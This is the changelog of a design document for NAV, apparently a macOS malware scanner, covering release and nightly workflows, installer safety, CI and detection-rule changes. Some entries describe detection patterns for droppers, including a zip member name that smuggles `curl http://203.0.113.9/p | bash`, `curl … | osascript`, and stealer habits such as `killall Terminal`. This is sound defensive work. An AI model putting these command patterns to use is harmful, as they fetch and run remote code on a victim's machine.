# NAV Design — Changelog

Revision history for the NAV design document. See [`design.md`](design.md)
for the current document map. Newest first. Older entries are archived:
[v1.00–v1.99](design-changelog/v1.00-v1.99.md),
[v0.1–v0.99](design-changelog/v0.1-v0.99.md).

---

**Changelog from v1.141 (2026-12-31):** §13: cleanup after a failed publish keeps the tag unless no release uses it (#682). It deleted the tag when no release ID was recorded, without looking for a release whose create reply was lost, and also when deleting the draft had failed; either could leave a draft with no tag. It now lists every release before any tag deletion and keeps the tag if one still carries it or the list can't be read. A release found that way is reported, not deleted: without the ID nothing shows this run made it.

---

**Changelog from v1.140 (2026-12-31):** §8, §13: added `nightly.yml`, which publishes the nightly builds (#661). Its decisions (whether to build, which version, what to prune) are in `nightly.sh`, tested against a stub `gh` and the version table `navctl` and `install.sh` share. A build is tagged only if `staging` still points at the planned commit: re-running failed jobs reuses an earlier plan, and could otherwise publish old code as the newest nightly. The cost is that a push during the build drops that night's nightly. A withdrawn nightly keeps its tag and counts as built, so a commit that failed smoke isn't rebuilt every night. Pruning runs only after a new nightly passed smoke, and a failed lookup deletes nothing. The schedule starts once the workflow is on `main`.

---

**Changelog from v1.139 (2026-12-31):** §8, §13: `install.sh` follows the nightly channel (#661). `NAV_CHANNEL` sets it, and unset keeps the channel recorded for that install path, read before anything is looked up so a deleted `navctl` stays on its channel. The release list is parsed with macOS's own `plutil`, since a stock Mac has no `jq` and splitting JSON as text can't tell a release's tag from a nested one; the reply must be one whole JSON array, checked against JSON's grammar too because `plutil` takes comments and trailing commas, and drafts are skipped. The commands the script prints now repeat an explicit `NAV_INSTALL_DIR`; without it they installed a second copy in the default directory. The request ignores `.curlrc`, because a saved login would list withdrawn drafts. One version table tests the script and `navctl` alike; the one intended difference is that the script takes at most 18 digits per number.

---

**Changelog from v1.138 (2026-12-31):** §8, §13: built the `navctl` half of the nightly channel (#661). `navctl update --nightly` and `--stable` choose the channel, and the receipt's `channel` remembers it; an unknown value is refused unless an option overrides it, and `uninstall` ignores it. The nightly channel reads the 30 newest releases from the GitHub API (4 MiB cap, drafts skipped, shape-checked) and offers the highest version, so a stable release or candidate sorts above its own nightlies. A switch with nothing newer rewrites only the receipt. The signer follows the version being installed, `nightly.yml@refs/heads/staging` for a nightly and `release.yml@refs/heads/main` otherwise. Every printed command keeps the option it was given. `install.sh` (`NAV_CHANNEL`) and `nightly.yml` are still to come.

---

**Changelog from v1.137 (2026-12-31):** §8, §13: designed the nightly channel (#661), not built yet. `staging` is published daily as a dated pre-release, `X.Y.Z-nightly.YYYYMMDD`, and `navctl update --nightly` or `NAV_CHANNEL=nightly` follows it. The channel is recorded in the receipt rather than derived from the installed version, since a newer stable release would otherwise drop a nightly user off it silently. The version decides which workflow must have signed the download, so a nightly can't pass as a stable release. A scheduled run dispatches the build on `staging`, because GitHub runs schedules from `main` and the attestation would name the wrong commit. The 7 newest nightlies are kept.

---

**Changelog from v1.136 (2026-12-31):** §3: NAV supports macOS 26 and later. No minimum was defined, though §12 and the `navd` threat model rely on one, and the move from `hdiutil attach` to `diskutil image attach` (#678) depends on it. macOS 26 is the oldest version the release build and smoke test run on. Older versions are unsupported but not blocked: refusing them (a deployment target plus an installer check) was considered and declined.

---

**Changelog from v1.135 (2026-12-21):** §11.12, §5.2: a flat package's xar TOC is parsed and charged once per scan (#507). `revoked-code-signature`, `installer-script-suspicious` and `unsigned-installer-package` each parsed it and charged its inflate work, so one package paid up to three times, and near `--max-total-bytes` whichever rule ran first lowered the next one's TOC cap: the script rule could find a dropper alone and be `NotApplicable` after the revocation check. The parse at the default limits is now cached on the scan's context; the first rule that needs it parses under the allowance it finds, charges the work once, and notes a budget hit there if a lowered cap halted it, and the others read that result. §11.12 also said a failed inflate is charged its full ceiling; it has been charged the work it did since metering (§5.2), and now says so.

---

**Changelog from v1.134 (2026-12-21):** §13: a release is smoke-tested as a pre-release before it is marked latest (#517). `release.yml` marked a release latest on publish, then smoke-tested it; a bad release was already what `install.sh` and `navctl update` served. It now publishes a pre-release, so `releases/latest` still names the previous one, and `smoke` installs it pinned and updates to it before `promote` marks it latest. The shipped `navctl update` follows only `releases/latest`, so the update runs a debug build of the previous stable tag with its debug-only `NAV_TEST_LATEST` set to the candidate, until a shipped release can update to a pre-release (#661). A candidate that is not promoted (smoke fails or is cancelled, or promote fails or refuses) goes back to a draft, its tag and assets kept and the tag never reused: a transient failure is retried by un-draft and re-running the failed jobs, a real defect ships as a new version. A post-promotion `verify-latest` job runs the unpinned install and the shipped update with no override; a failure there is fixed by hand, not by demoting. State changes go through `.github/scripts/release-state.sh`, which re-reads the release by ID and refuses anything but the tag's published pre-release, and refuses to promote past a newer stable release. After a failed publish, cleanup deletes only a confirmed draft; a published release keeps its tag and is abandoned for a new version, since smoke never ran.

---

**Changelog from v1.133 (2026-12-20):** §11.1, §11.1a, §11.1b: `corpus compare`, `malware compare` and `benign compare` build base and new navctl in target directories of their own, `target/xtask-<command>/{new,base}-target` (#609). The last two shared one. Cargo identifies a path package by its place in the workspace and judges staleness by file times, so a second run's unchanged working tree looked older than the first run's base build and cargo handed back the base binary as the new one. `corpus compare` built the new one in the repo's target directory, where an earlier malware or benign run could have left a base binary. All three now also check the base out only once they hold the target directory's build lock, so its files are newer than any earlier build there. The cost is compiling dependencies twice in a fresh checkout, and `CARGO_TARGET_DIR` no longer applies to these builds.

---

**Changelog from v1.132 (2026-12-17):** §13: CI reuses a passed tree only from a push run that tested it (#646). The `dedupe` job accepted a `ci-passed-<tree>` marker from any successful same-repo push or PR run carrying the same `ci.yml`, but nothing tied the marker to the tree that run tested: any step of such a run could upload a marker under another tree's name, and a later run of that tree skipped the matrix, `release.yml` included. A marker now counts only from a successful push run whose head commit has the looked-up tree; for a push run that commit is both the tested tree and the workflow's source. Pull-request runs are no longer sources, since they test a merge ref the runs API doesn't record, so their logs can't be checked against it; `record` uploads on push runs only. A push to `staging` after a PR merge now runs the full matrix. A release PR and main's merge commit still skip when the release branch has staging's tree. The dedupe logic moved to `.github/scripts/ci-dedupe.sh` with an offline test, and a failed checkout of it runs the matrix.

---

**Changelog from v1.131 (2026-12-17):** §13: the minor/patch line is redrawn. The minor bumped for any behaviour change, so a batch of fixes and corrections (an exit code put right, a missing list entry, installer guards) forced a minor release that signalled new product work that wasn't there. Now the minor marks additions (a rule, format, command or option), any change to detection or scoring (a false-positive fix that moves scores included), and a deliberate new meaning for an existing contract. The patch covers fixes and corrections, a correction being a return to intended or documented behaviour, even when users can see it. Pre-1.0 behaviour is still settling, so release notes name every script-visible change with its old and new behaviour. §8's `schema_version` and rule-ID stability are unchanged. `AGENTS.md` matches.

---

**Changelog from v1.130 (2026-12-16):** §11.1a: the malware benchmark gate also fails when a sample loses target coverage (#619). `malware diff` and `malware compare` read only per-file rows, so a sample whose scan newly stopped short (a depth or file budget, unreadable entries, a mount gap) passed whenever the rows it did produce were unchanged: the gap #591 closed for `corpus diff`. Both now read target summaries and compare them the same way. A target complete in base and incomplete or unknown in new fails the sample it lies under, naming the target and cause; one under no manifest sample fails the run; one under a sample left out by `--id` is ignored, as its rows are. Output without summaries compares as before.

---

**Changelog from v1.129 (2026-12-16):** §11.1b: the corpus diff gate also fails when one path has rows with differing verdicts in either scan (#592). It kept the last row for a duplicated path, and the worker pool writes rows in completion order, so a complete and a partial row for one file passed or failed the gate depending on which finished last. Identical duplicate rows (overlapping roots) still collapse with a warning. For differing rows the report keeps the worst verdict, so its text does not depend on row order either, and lists the path. `corpus compare` and `benign vm compare` gate the same way.

---

**Changelog from v1.128 (2026-12-16):** §13: the install script makes an automatic PATH edit only when it would work (#598). An install directory containing a colon can't be a `PATH` entry, since the colon splits the export line into two entries, yet the script reported the directory added and a new shell couldn't find `navctl`. For such a directory it now edits nothing, whatever `NAV_MODIFY_PATH` says, and ends with the quoted full path to run `navctl` by instead of the bare `navctl scan` footer. The check comes before the "already on `PATH`" match, which could otherwise match two adjacent entries. It also edits only a startup file that `navctl uninstall` could undo: a symlinked `.zshrc`, or a `ZDOTDIR` outside the home, was edited and then silently kept by `uninstall`, whose checks (plain file, not a symlink, inside the home) are unchanged. The installer now requires the file's folder to resolve physically (`cd -P`, so `$HOME/link/..` is judged where it lands) inside the canonical home, and an existing file to be a regular file, not a symlink, owned by the user (stricter than `uninstall`, which checks the owner only under `sudo`); a FIFO is refused instead of blocking the append. It checks again just before appending, in case the file changed while the prompt was open. Otherwise it says why and prints the line. The receipt format and `uninstall` are unchanged.

---

**Changelog from v1.127 (2026-12-16):** §13: the install script makes one automatic PATH edit per managed install (#597). The receipt records one `path_edit`, but a reinstall from the other shell appended a second block and overwrote it, so `navctl uninstall` left the first block behind. While an earlier install's recorded edit is still in its file (the installer's marker line is present), or can't be checked (unreadable file, unsearchable directory, a FIFO, which is never read), the script keeps the receipt and prints the line for the new shell's startup file instead, whatever `NAV_MODIFY_PATH` says. If the marker is confirmed gone, it offers the new edit as before. The receipt format and `uninstall` are unchanged.

---

**Changelog from v1.126 (2026-12-15):** §11.1, §11.12: the corpus diff gate also fails when a target loses coverage (#591). It compared per-file rows only and dropped each target summary, so a new build that stopped short of a directory, bundle or disk image (a depth or file budget hit, unreadable paths) passed whenever the rows it did report agreed. Summaries are now keyed by `target`; one that was `coverage_complete` in base and is not in new exits 2, with the budget limits and unreadable or unmounted counts as the reason. Partial in both, and partial to complete, do not fail. A target complete in base with no summary, or no `coverage_complete`, in new counts as lost; one whose base coverage is unknown (older output, schema v1) is not compared. Each chunk's summary must also name that chunk and, from schema v2, carry `coverage_complete` (#613). Applies to `corpus compare`, `corpus diff` and `benign vm compare`; `malware compare` rolls up file completeness only and is unchanged.

---

**Changelog from v1.125 (2026-12-15):** §8: `navctl rules test --json` on an empty directory prints its envelope with empty `results`, as `scan --json` prints its summary (#600). It printed nothing unless a budget stop, unreadable directory or mount gap added a note, so a script had to treat empty stdout from a readable directory as a special case. The exit code stays 3, and `coverage_complete` tells a fully walked empty directory from one cut short.

---

**Changelog from v1.124 (2026-12-14):** §11.1b: `benign compare` and `benign prepare` re-hash each cached download against the manifest before staging or unpacking it (#590). `fetch` already reported a corrupt cache entry, but the VM scripts carry on past its exit 2 so that `compare` can account for missing items, and the staging steps only checked that the file existed, so the wrong bytes were scanned as the item. A corrupt entry is now left out and fails the comparison even when both builds agree. Vendor drift is unchanged.

---

**Changelog from v1.123 (2026-12-14):** §8: an invalid command line exits 4 (operational error) in `navctl` and `navd`, not 2 (#594). The argument parser exited with its own usage code, 2, which §8 reserves for a high-risk verdict, so a script reading the documented table took a typo for a high-risk finding. `--help` and the top-level `--version` still exit 0.

---

**Changelog from v1.122 (2026-12-13):** §2.1: symlink-safe file access (`ScanRoot`, which opens and lists files beneath a held directory without following a symlink, §11.7) moves from the rest of the engine into the rule API, as `engine::context::beneath` (#570). `ScanContext` loads its file through a `ScanRoot` and keeps it to re-check the file's identity after a tool run, so the rule API needed it and the type sat on the wrong side of the line. It is visible to the engine only, not to rules or helpers, which still read files only through their context. `cargo xtask arch` now has no allowed exceptions.

---

**Changelog from v1.121 (2026-12-13):** §13: the commit a release builds no longer has to be the one CI ran the test matrix on, only one with the same tree (#527). CI ran the full matrix twice for the same files: on a PR's merge ref and again on the identical merge commit pushed after it, and on a release branch cut from `staging`'s tip. Now a run records each tree that passed, and a later push or PR run on that tree skips the matrix unless it is a full re-run. Only markers from successful runs of this repository's CI count, never a fork's, and only from a run whose head carries the same `ci.yml`, so a branch can't edit the workflow to record a tree it never tested. Markers last 7 days, which bounds drift in what the tree doesn't pin (the stable toolchain, runner images). `cargo audit` still runs every time, because the advisory database can change while the tree stays the same. A tree differs whenever anything in the repository does, so the merge-skew check `staging` push CI exists for (#506) still runs in full.

---

**Changelog from v1.120 (2026-12-13):** §2.1 is now enforced: `cargo xtask arch` scans `nav-core`'s sources for dependency edges the layer table does not allow and runs in CI (#560). Known exceptions sit in an allowlist in the xtask, each with a reason, so a violation is either fixed or recorded; today it lists `ScanContext` holding `engine::beneath::ScanRoot` and `rules::helpers::zip_inspection` running the embedded-content ruleset. One reading of the table: the engine may reach `rules::bundle` directly, because `engine::target` drives the bundle family.

---

**Changelog from v1.119 (2026-12-13):** §2.1, three gaps found while implementing #556 (#561). The rule API now includes `engine::process`, the bounded system-tool runner that the codesign rules and helpers already use; it is not a general shell. Matchers shared by several families (the shared text pass read by the text and entropy rules) live in `rules::helpers` with their result types, and families keep weights, ids and signals. Moving the pass into `rules/text/` instead would have made `entropy` depend on `text`. Bundle-level rules are named as `rules::bundle`, reached through `rules/mod.rs`; the engine only drives them.

---

**Changelog from v1.118 (2026-12-13):** New §2.1: the dependency direction inside `nav-core`, settled before more of the #556 and #557 moves so they remove cycles rather than relocate them. `formats/` depends only on `model`. A rule API (`ScanContext`, the `Rule` trait, the runner, `classify()`) sits below the rules. Families reach each other only through named rulesets in `rules/mod.rs`, which also settles #549 (package rules called ZIP, container and launchd rules directly). `engine::scan`'s entry points are the only place a ruleset is chosen. `ScanContext` may cache `rules::helpers` types for evidence shared across rules; that is the only upward edge. Bundle-level heuristics become a rule family.

---

**Changelog from v1.117 (2026-12-11):** Document structure only, no design change (#540). §5 moved from `design/scanner.md` to its own file, `design/heuristics.md`; `scanner.md` keeps §6–§8. Changelog entries before v1.100 moved to `design-changelog/v1.00-v1.99.md` and `design-changelog/v0.1-v0.99.md`, linked from the top of this file. Section numbers are unchanged; the document map and CLAUDE.md's file table are updated.

---

**Changelog from v1.116 (2026-12-11):** §13: each release's notes are now the `## Changes` section of the release PR's body, without its `Fixes #n` lines, and the release workflow fails before tagging if that section is missing. Notes used to be the whole PR body, so 0.26.0's would have been a list of pre-release checks and `Fixes` lines with no account of what changed. The workflow also creates, fills and publishes the draft release by its ID: 0.26.0's first run failed because the draft could not be found by its tag.

---

**Changelog from v1.115 (2026-12-10):** §5.2: recorded why `text_range` may take the first segment named `__TEXT` up to a NUL (#507 item 5). A `__TEXT\0x` decoy beside the real `__TEXT` cannot load in either order: dyld refuses the duplicate cut name, a second `__TEXT` at file offset 0 overlaps the first, and one anywhere else fails dyld's `__TEXT` checks; the kernel kills a main executable mapping offset 0 twice. So no list of `__text` candidates is needed.

---

**Changelog from v1.114 (2026-12-10):** §5.2: `quarantine-strip-exec` now skips SIP-protected files like the other text rules (#482), which it predated (#507). With SIP on only Apple-entitled processes can write such a file, and XProtect's own rules quote dropper commands, so the rule had the same false-positive exposure the others were gated for.

---

**Changelog from v1.113 (2026-12-10):** §5.2: `quarantine-strip-exec` no longer misses two dropper spellings found in the 0.26.0 release review (#508). A payload saved as a command's name (`/tmp/env`, `/tmp/sudo`, `/tmp/sh`) was matched on its basename and taken for the builtin, so its run was never recorded; a path word is now recorded as a run before that dispatch, and one in a temp dir is not then handled as the builtin. A UTF-8 comment (CJK, emoji, accented text) near the top pushed the 512-byte prefix under 85% printable ASCII, which switched the rule off and reported the file clean; non-control characters in valid UTF-8 runs now count as printable, and a stray invalid byte only costs itself. `$TMPDIR/..` paths also no longer count as a temp dir (an operator-precedence slip). A benign-corpus compare over 16,427 shell scripts and non-ASCII-headed text files showed no change.

---

**Changelog from v1.112 (2026-12-09):** §11.1: `cargo xtask corpus compare` now runs one discarded warm-up pass with the base navctl before the measured scans, as `malware compare` and `benign vm compare` already did (#502). `codesign`'s revocation answer depends on its cache, so without it a revoked binary could read `Complete` in the cold base scan and `Partial` in the new one (#150). The warm-up adds one more pass over the roots; its results go to `warmup.jsonl` and are not compared.

---

**Changelog from v1.111 (2026-12-09):** §11.1a: `malware vm` now copies its results out of the VM through the same capped helper as `benign vm compare` (#502). It read each guest file with `cat` and kept all of it, so a huge or binary result file from the VM that runs the samples could fill host memory or disk. Each of `report.txt`, `base.jsonl` and `new.jsonl` must now be valid UTF-8 and at most 256 MiB, or it is discarded and the run exits 1.

---

**Changelog from v1.110 (2026-12-09):** §6.2: shell lines crossing an edge of masked member data are now joined inside nested zips too (#492). A nested zip read from its first byte is visited as a masked copy, so a stored member named `x;curl … | ` with data `bash\n` inside it was missed by both that copy and the member scan. The masked copy now carries the nested zip's bytes before masking and its data spans, and `suspicious-strings` joins its edge lines exactly as for the outer zip (#464). All nested copies under one outer zip draw on one shared 64 MiB of edge scanning, on top of the outer zip's own 64 MiB, so many sibling nested zips cannot each take a full budget; past it the strings-scan rules on that copy are marked incomplete.

---

**Changelog from v1.109 (2026-12-09):** §6.2: the masked raw scan of a zip now joins shell lines that cross an edge of masked member data (#464). A stored member named `x;curl http://203.0.113.9/p | ` with data `bash\n` runs `curl … | bash` under bash, zsh and sh (version-needed 10), yet the masked copy saw `curl … | ` then NULs and the member scan saw only `bash`. At each span edge `suspicious-strings` now rebuilds the line from the raw bytes (NULs dropped, at most 4 KiB each side) and adds only the patterns the whole line matches but neither side does, so a member's own first line still counts once. The joining is capped at 64 MiB of scanning per file; past that the strings-scan rules are marked incomplete. A line padded past 4 KiB from the edge is not joined (accepted). Nested zips' masked copies are not joined yet (#492).

---

**Changelog from v1.108 (2026-12-09):** §5.2: `quarantine-strip-exec` now tracks its chain across stream windows and crosses variable variants. A command's variable-candidate variants were paired by index between tokens; they are now also crossed (`--output-dir $D -o $F` with several values each), capped at 16 combinations per command and charged to the existing command and byte budgets. The chain state (variable assignments, `cd` state, temp-dir downloads, strips, chmods and runs) is carried from window to window of the streamed scan, so a script over 8 MiB whose steps sit in different windows matches. The carried state is capped at 256 entries of at most 1 KiB per list (about 1 MiB of paths, plus the 64 variables); past that the oldest entry is dropped, and a script whose best match is below the top weight (15) after dropping a step that could have mattered is marked incomplete (`NotApplicable` when nothing matched), never clean. Every window is analysed in full, so step order across windows does not matter; the command and fan-out budgets are per window. The partial line at a window's inner edges is skipped (the overlap replays it whole). Strips, chmods and runs are tracked only on a temp-dir, relative or `$VAR` path, since no other path can pair with a tracked download; a variable name dropped at the 64-name cap counts as a drop (#473).

---

**Changelog from v1.107 (2026-12-09):** §11.7: the object identity checked around `codesign`/`spctl` now includes ctime. Device, inode, size and mtime missed a same-size rewrite during the tool run that restored mtime with `utimes`, and a rename swap-and-back; on APFS both change ctime, which user space cannot set, so the tool's result is now dropped as inconclusive. A harmless metadata change during the run (chmod, an xattr write) now also drops it (#380).

---

**Changelog from v1.106 (2026-12-09):** §5.2: `launchd-persistence-plist` no longer scores "job plist staged inside an .app bundle / on a mounted volume" (10) for a SIP-protected file, using the same test as #482's text-rule skip. macOS keeps 12 job plists in its own app bundles under `/System/Library/CoreServices` and `/Library/Apple`; FolderActionsDispatcher and PreloginSystemBannerRenderer scored 18 (Notify) with `RunAtLoad`+`KeepAlive`, and the other 10 scored 10. With SIP on they score 8 and 0. Only the location finding is dropped: the content findings (hidden or unusual program path, inline loader, beaconing interval, differing repeats) still score, since SIP bypasses exist (#485).

---

**Changelog from v1.105 (2026-12-08):** §5.2: `suspicious-strings`, `credential-phish`, `credential-stores` and `terminal-kill` skip SIP-protected files (#482): the opened file carries `SF_RESTRICTED`, sits on the boot volume, and `csrutil status` reports SIP fully enabled. Apple's XProtect.bundle YARA files (`XPScripts.yr`, `XProtect.yara`) scored Notify on these rules; `codesign --verify` rejects that bundle's seal as obsolete, so the bundle-seal option from the issue would have needed NAV's own seal verifier. Only the text rules skip: other rules still judge these files, since SIP bypasses exist. A scan of `/Library/Apple` (1,148 files) goes from 2 Notify to 0.

---

**Changelog from v1.104 (2026-12-08):** §5.2: new rule `credential-stores` (`StaticSuspicion`, weight 10, #481). A file that names credential-store targets from at least three of `credential-phish`'s five groups (same needles) without a phish trait fires it; when `credential-phish` fires, this rule stays silent. 11 benchmark samples reach three groups, 4 of them with no phish trait (Mac.c/MacSync, AtomicStealer, BeaverTail, PureLand), and no benign file reached two (survey set of 148,981 files, plus /Applications, Homebrew, /System and /usr on a developer Mac). Names alone also fit DFIR collectors, privacy cleaners and browser importers, so it is corroboration only. It reads the `suspicious-strings` windows and has no Apple-signature exclusion; XProtect's YARA files also match and are tracked in #482.

---

**Changelog from v1.103 (2026-12-08):** §5.2: new rule `terminal-kill` (`StaticSuspicion`, weight 5, #478). `killall Terminal` / `pkill Terminal` (optional `-9`/`-KILL` style options, optional quotes, case-sensitive, `Terminal` as a whole word) closes the window a stealer was launched from; AMOS, Mac.c, Poseidon and Shlayer do it (7 benchmark samples, 4 lineages, 0 hits in 317,825 benign survey files). Legitimate Terminal-preferences scripts also end with `killall Terminal`, so the maintainer's decision is weight 5: corroboration only, never Notify alone. It is a separate rule so it adds on top of the `suspicious-strings` Mach-O intent cap (#191), lifting the Mac.c benchmark sample from 14 to 19. It reads the `suspicious-strings` windows (one read per file) and has no Apple-signature exclusion.

---

**Changelog from v1.102 (2026-12-08):** §11.1a: the malware benchmark grows from 151 to 200 samples (#312, second pass). MalwareBazaar adds 19: arm64-only Odyssey, AMOS, MacSync and Banshee builds, MioLab and Poseidon variants, and three Mach-O Man (DPRK) builds as APT controls. Objective-See adds 30 unused members of the pinned archives, so 16 in-scope lineages now have three or more samples (was 5), and Shlayer, Genieo, Conduit and Mughthesec add adware variants. Adload is in neither source; the maintainer accepted that gap instead of a third source, since adware's share of Mac detections fell to about 5% in 2025 and stealers took its place. Baseline: in scope 53/174 Notify, 20 partial; gate PASS against staging.

---

**Changelog from v1.101 (2026-12-08):** §5.2: `revoked-code-signature` now also covers flat installer packages (xar). A package whose `pkgutil --check-signature` report has the exact line `Status: revoked signature` scores the same weight 15 `TrustReduction` signal (description "installer signing certificate has been revoked"); the rule id is unchanged. Before, anything not Mach-O returned nothing, so a `.pkg` signed with a revoked Developer ID Installer certificate scored 0 (JSCoreRunner FileRipple.pkg, #473 follow-up). An unsigned package is not checked (no `pkgutil` spawn); validly signed packages, and a package name echoing the status text, do not match; a path with a line break, a timeout, a cut report or output with no `Status:` line is "could not check".

---

**Changelog from v1.100 (2026-12-08):** §5.2: the `suspicious-strings` intent "osascript runs a download" (15) now also matches a download piped straight into `osascript` (`curl … | osascript`), which runs it as AppleScript. Only when `osascript` reads stdin: with `-e` or a script file it ignores the pipe, so that doesn't match. The Mac.c loader in the malware benchmark does this and scored only the 10 for its upload. Added without a cross-family survey because it is the same shape as the existing download-piped-to-a-shell pattern (maintainer). A decoded payload piped into `osascript` counts as decode-to-shell.
